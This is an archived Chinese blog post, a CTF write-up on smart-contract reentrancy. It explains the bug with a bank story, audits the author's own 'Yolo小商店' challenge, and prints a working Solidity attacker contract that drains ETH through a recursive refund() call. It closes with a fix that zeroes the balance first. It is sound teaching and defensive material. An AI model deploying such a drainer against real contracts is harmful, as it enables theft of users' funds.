---
title: BlockChain Reentrancy
author: Yolo の Blog
blog_name: Yolo の Blog
blog_url: https://www.yo1o.top/
source_url: https://www.yo1o.top/posts/ctf-study/blockchain_reentrancy
published_at: '2026-11-16'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Yolo
- CTFer
- SRC
- cve
- agent
- pentest
summary: 区块链考点之一：重入攻击(Reentrancy)
license: 版权归原作者所有
content_hash: sha256:c6fe86a9649a049334daba0f6d79627d698706ff6b49a4e45b067267afa5881a
---

> **原文标题**：BlockChain Reentrancy
> **作者 / 博客**：Yolo の Blog（[Yolo の Blog](https://www.yo1o.top/)）
> **原文链接**：<https://www.yo1o.top/posts/ctf-study/blockchain_reentrancy>
> **发布日期**：2026-11-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 目录

热爱本身不求回报，但被看见的热爱能走得更远。

![微信 · 扫码赞助](./images/01.webp)

微信

![支付宝 · 扫码赞助](./images/02.webp)

支付宝

![以太坊 (ETH) · 扫码赞助](./images/03.webp)

以太坊 (ETH)

0%

![](./images/04.webp)

### 站点统计

已运行 52 天

最近更新于18 天前

累计记录 14.9k 字

已运行 52 天

## 相关文章

- [SSTI studyctf-study · 2026-12-14](/posts/ctf-study/ssti_study/)
- [CTF2 pwn 刷题小记wp-vault/ctf2 · 2026-11-19](/posts/wp-vault/ctf2/pwn/)

思维导图

1. [文章列表](/posts/)
2. ›ctf-study (2)[ctf-study2](/categories/ctf-study/)[wp-vault1](/categories/wp-vault/)[wp-vault/ctf21](/categories/wp-vault/ctf2/)[折腾记1](/categories/%E6%8A%98%E8%85%BE%E8%AE%B0/)
3. ›此文章

# BlockChain Reentrancy

2026年11月16日·[#ctf-study](/categories/ctf-study/)[CTF](/archive/?tag=CTF)/[BlockChain](/archive/?tag=BlockChain)·2724 字 14 分钟

浏览量加载中... 分享  朗读

最后更新于 2026-11-16，部分内容可能已过时

人工编写

区块链考点之一：重入攻击(Reentrancy)

封面图

![BlockChain Reentrancy - 封面图](./images/05.webp)

## Re-entrancy

重入攻击是我们学习Web3的路上最常见的考点之一，它核心逻辑只有这一条：**攻击者通过递归调用合约函数，在合约状态未更新前重复执行操作，从而非法获取资产或信息**

是不是有点感觉像线程竞争？嘿嘿，实际并没有那么复杂，具体请看下面的情景再现

### 情景再现：一场由1ETH引发的盗窃案件

在以太坊中，有一个叫`CryptoBank`的去中心化银行

它允许任何人存入ETH,也允许用户随时取回自己的存款

一切看起来都很正常，它自始至终都进行着三步操作：`用户存钱/取钱 -> 资金流向银行/用户 -> 账户额度增加/减少`

看起来都很正常，直到有一天，一个攻击者盯上了它

#### 第一幕：看似正常的银行

`CryptoBank`目前有以下资产：

![](./images/06.webp)

normal

攻击者发现，`CryptoBank`的提款流程存在一个设计问题：

**银行会先把钱转给用户，然后才更新用户的账户余额。**
这是不是意味着在一轮提款过程中，银行给用户取钱的时候，还没有意识到用户已经取过钱？

攻击者很敏感的想到，这可能是一个机会

#### 第二幕：第一次提款

第二幕开始之前，攻击者需要作为普通用户，向银行存入1ETH，此时对应账号的额度增加

现在，攻击者向银行发起“我要取钱”的请求，银行先检查攻击者的账户：

> 你的账户余额是1eth，可以正常提款

判断通过，于是银行准备给攻击者转账1ETH。但就在这时，发生了一个意想不到的事情，攻击者提供的并不是一个普通的钱包地址，而是一个智能合约！当银行把ETH转给它后，它会自动执行一段预先设计好的逻辑，只做了一件事：它没有直接结束交易，而是再次向`CryptoBank`发起提款请求，这就是问题所在，因为合约没有正常结束，所以银行此时也不知道，这1ETH到底有没有提出来

因此银行还没有来得及把攻击者的账户余额从1ETH修改成0ETH，当第二次提款请求到来时，银行检查账户：

> 你的账户余额是1eth，可以正常提款

银行又转出了1ETH

#### 第三幕：攻击开始失控

攻击者发现这个方法可行，于是继续重复刚才的操作，这种攻击可以将银行存储的所有代币都提取出来的，直至攻击结束，银行的提款流程终于执行到了最后一步：将攻击者的账户余额设置为0，但此时已经晚了，攻击者已经利用尚未更新的账户状态，完成了多次提款

#### Summary

这就是重入攻击，理解起来很轻松吧，它和我们实际生活中有点点违背常识的是，合约地址同样可以存储代币，其实这样理解就通了，区块链的世界，就是由各种功能的合约组成的，我们的钱包就可以看作一种合约，它能用来存钱，转账，登录管理等操作，因此，正常的交易合约地址可以被看作一个临时钱包，不管你想往里面存多少代币都无所谓

![](./images/07.webp)

summarize

这就是Web3中的`Reentrancy Attack`(重入攻击)

### Review

假如说，你是`CryptoBank`的开发者，你会怎么修改银行的业务来规避这个高危漏洞？

我前面说过，攻击者之所以能利用，无非就是发现，银行是先转钱，再扣余额的，那么我们把这个流程顺序调换一下，不就把漏洞堵死了么？

## Warm UP

> ?CTF2026-W4-Yolo小商店

做个题热身一下，这是我给?CTF2026的week4上的一个重入攻击入门题,题目环境：[传送门](https://www.ctfplus.cn/problem-detail/2119756719109181440/description)

第一步是审计合约，合约代码真的不复杂

前半部分看上去复杂，但实际上是在定义一堆商品的数量、定价

![](./images/08.webp)

tables

如果实在懒得看，就不看，我题目描述说的很清楚，我flag的价格是50eth，知道这一点即可

后半部分的一堆函数申明是我们必须要学会审计的，因为它们可以让我们梳理合约对外暴露了哪些接口

![](./images/09.webp)

contact

总共就8个函数

对应功能如下：

| 函数 | 功能 |
| --- | --- |
| deposit() | 存款 |
| buygift() | 购买gift |
| buywish() | 购买wish |
| buyflag() | 购买flag |
| refund() | 退款 |
| balanceOf() | 查询余额 |
| solved() | 查询通过状态 |
| receive() | 接收ETH |

我们需要分析下资金流向，不难发现，我们想购买商品，还必须往合约内部余额充值，感觉就像玩游戏买皮肤，但是我们需要先充点券

这部分操作由`deposit()`实现

```solidity
function deposit() external payable {    require(msg.value > 0, "Store: zero deposit");    _balance[msg.sender] += msg.value;    emit Deposited(msg.sender, msg.value);}
```

逻辑如下：

- 检查存款金额是否大于0
- 将ETH记录到用户内部余额
- 触发存款事件

接着我们看购买函数

```solidity
function _buy(uint256 itemId) internal {    Item storage item = _items[itemId];
    require(        _balance[msg.sender] >= item.price,        "Store: insufficient balance - call deposit() first"    );
    if (itemId == ITEM_3) {        require(!_flagBought, "Store: flag already sold");        _flagBought = true;        emit FlagPurchased(msg.sender);    }
    _balance[msg.sender] -= item.price;    _refundable[msg.sender] += item.price;    item.sold += 1;
    emit Bought(msg.sender, itemId, item.price);}
```

显示更多显示更少

主要看这一部分，购买商品时：

```solidity
_balance[msg.sender] -= item.price;_refundable[msg.sender] += item.price;
```

也就是说，购买商品相当于将可用余额转换成可退款金额，可以变相看作扣钱，接下来我们可以将商品按照原价退了，在我的设计中体现的效果是：可退款余额增多和可用余额减少的值是一样的

这里有个相当直观的图

![](./images/10.webp)

buy

到这里，大家应该注意到了，购买商品并不会真正消耗掉ETH，而是改变了合约内部记录的两个数值，这意味着退款函数变得非常重要

那就来审计下合约是怎么退款的吧

```solidity
function refund() external {    uint256 amount = _refundable[msg.sender];    require(amount > 0, "Store: nothing to refund");
    (bool ok,) = msg.sender.call{value: amount}("");    require(ok, "Store: refund failed");
    _refundable[msg.sender] = 0;
    emit Refunded(msg.sender, amount);}
```

它先获取用户的可退款金额，如果金额大于0，才能正常退款，否则无效

接下来它会向用户转账：`(bool ok,) = msg.sender.call{value: amount}("");`

这里出现了一个很关键的函数：`call()`

它会向`msg.sender`转账，并将控制权交给接收方，注意，这里的接收方不一定是普通钱包，也可以是攻击者自己部署的智能合约，假如攻击者是智能合约，那么接收到ETH后，可以执行自己的`receive()`或`fallback()`，这意味着攻击者有机会再次调用`Challenge.refund()`

好啦，先分析到这里，有没有意识到漏洞点？这里的call就特别像web的include包含，很像python的import导入，一旦我们将能够循环取款的攻击合约压到链上，挑战合约就能主动帮我们调用攻击合约里的循环退款取钱的操作

> 注意，我说的只是像，但是你完全不能自定义一个将钱全部转到你账户的攻击合约，具体的限制有多条，比如说，攻击合约实质上，只能调用挑战合约对外暴露的一些接口，是不可以自定义其它函数功能让挑战合约调用的，感兴趣的话，可自行研究一二

对了，仔细观察一点，就是`_refundable[msg.sender] = 0;`这行代码是在外部转账之后才执行的！也就是说当攻击者收到ETH并触发回调时，`_refundable[attacker] = 5 ETH`依然成立，这才是重入攻击的充分必要条件！！！

那么我们接下来可以构造一个本题的攻击思路：

首先，攻击者需要一个恶意合约，结合我们的初始余额10eth，足够买一个gift，那么挑战合约的职责是：

1. 向 Challenge 存入 ETH（超过5eth即可）
2. 购买一个 gift，获得 5 ETH 的可退款额度
3. 调用 refund
4. 收到退款时，通过回调再次调用 refund
5. 重复获取 ETH，直到达到预期金额
6. 将获取的 ETH 重新存入钱包中
7. 购买 50 ETH 的 Flag

至于其它函数似乎没有审计的必要了，到这里就够了

那么我手写的攻击合约如下：

```solidity
// SPDX-License-Identifier: MITpragma solidity ^0.8.24;
interface IChallenge {    function deposit() external payable;    function buygift() external;    function refund() external;}
contract Attacker {    IChallenge public challenge;    address public owner;
    constructor(address challengeAddress) {        challenge = IChallenge(challengeAddress);        owner = msg.sender;    }
    // 开始攻击    function attack() external payable {        require(msg.sender == owner, "Not owner");        require(msg.value >= 5 ether, "Need 5 ETH");
        challenge.deposit{value: 5 ether}();        challenge.buygift();        challenge.refund();    }
    // 重入回调    receive() external payable {        if (address(challenge).balance >= msg.value) {            challenge.refund();        }    }
    // 将攻击获得的 ETH 提取到自己的钱包    function withdraw() external {        require(msg.sender == owner, "Not owner");
        uint256 amount = address(this).balance;        require(amount > 0, "No ETH");
        (bool ok,) = payable(owner).call{value: amount}("");        require(ok, "Withdraw failed");    }}
```

显示更多显示更少

注意，这是重入攻击成功的样子

![](./images/11.webp)

win

接下来购买flag即可，但是要注意，在我设计的场景中，一定要充值，再买flag，最后触发solved即可

![](./images/12.webp)

flag

回到链上检查，拿到flag

![](./images/13.webp)

getflag

### how to fix

> 自从经历过几次awdp比赛后，我发现学习安全问题，只会解决问题，拿到flag还不太够，必须学会怎么修复，这样的学习更有意义

我前面说过，重入攻击的核心问题就是攻击过程中，银行是先转账然后再更改数据的，那么这个流程进行一个简单的调换就能把漏洞修掉，正好，这也符合awdp的最小更改原则

![](./images/14.webp)

awdp

超级轻松的修复过程哦，只要我们先清零余额，漏洞就修复了

随意call，毕竟传递的参数amount已经归零了，就算这里依然能递归，也没有本金去让它继续重入刷钱了，在我的项目中跑跑测试一下

![](./images/15.webp)

success

用原本的exp跑，发现交易失败，这意味着我们的fix是合理的

这篇文章到这里就结束了，Web3的水很深，我们都是小小的掌舵手，愿在接下来的旅程中，共勉！

> 关于我出的题目用到的环境，暂时还不打算开源，当然，我后面并没有收费的计划，只是总感觉ta应该再细细打磨，我计划在后面学习区块链的过程中，边学边改善，不久的将来，大家一定能看到ta的，然后我保证，我在学习过程中随手出的题都会开放在ctfplus平台中的，敬请期待后续的文章

[CTF2 pwn 刷题小记](/posts/wp-vault/ctf2/pwn/)

## 相关文章

- [SSTI studyctf-study · 2026-12-14](/posts/ctf-study/ssti_study/)
- [CTF2 pwn 刷题小记wp-vault/ctf2 · 2026-11-19](/posts/wp-vault/ctf2/pwn/)

### 评论区

目录文章评论

日历音乐主题

展开回顶部加友链

[ 音乐 ]

### 音乐

暂未播放

0:00/0:00

暂无歌词

找不到相关结果。

[ contents ]

[ 全部文章 ]

- 折腾记
- [Self-Hosted Remote](/posts/折腾记/self-hosted-remote/ "Self-Hosted Remote")
- ctf-study
- [SSTI study](/posts/ctf-study/ssti_study/ "SSTI study")
- [BlockChain Reentrancy](/posts/ctf-study/blockchain_reentrancy/ "BlockChain Reentrancy")
- wp-vault
- ctf2
- [CTF2 pwn 刷题小记](/posts/wp-vault/ctf2/pwn/ "CTF2 pwn 刷题小记")
